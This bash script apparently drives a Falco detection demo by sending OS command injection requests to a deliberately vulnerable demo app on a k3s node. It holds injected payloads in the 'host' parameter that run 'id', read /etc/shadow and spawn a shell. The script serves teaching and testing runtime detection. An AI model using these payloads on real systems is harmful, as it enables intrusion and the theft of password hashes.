#!/usr/bin/env bash
# Trigger the OS command injection in the vulnerable clean-demo-app, one step
# at a time, so each Falco alert lines up with one action on screen.
#
# Usage:  ./attack.sh <k3s-node-ip> [nodeport]
# Watch alerts in another terminal:
#   kubectl -n falco logs -l app.kubernetes.io/name=falco -f
set -euo pipefail

NODE="${1:?usage: attack.sh <k3s-node-ip> [nodeport]}"
PORT="${2:-30002}"
BASE="http://${NODE}:${PORT}/api/ping"

pause() { echo; read -rp ">>> $1 (enter to run) "; echo; }

pause "0) Benign request — a normal ping. Expect NO Falco alert... except note
       this app runs ping via a shell, so our custom rule WILL see a shell here
       too. That is the false positive we tune later."
curl -s "${BASE}?host=8.8.8.8" | tail -2

pause "1) Command injection: run 'id' as a new process in the container.
       Custom rule 'Shell spawned by web app' fires."
curl -s "${BASE}?host=8.8.8.8;id" | tail -1

pause "2) Read a sensitive file: /etc/shadow.
       DEFAULT rule 'Read sensitive file untrusted' fires out of the box."
curl -s "${BASE}?host=;cat%20/etc/shadow" | head -1

pause "3) Spawn a shell outright.
       Custom rule fires again; this is the 'attacker has a shell' moment."
curl -s "${BASE}?host=;sh%20-c%20id" | tail -1

echo
echo "Done. Switch to the Falco log terminal to show the alerts."
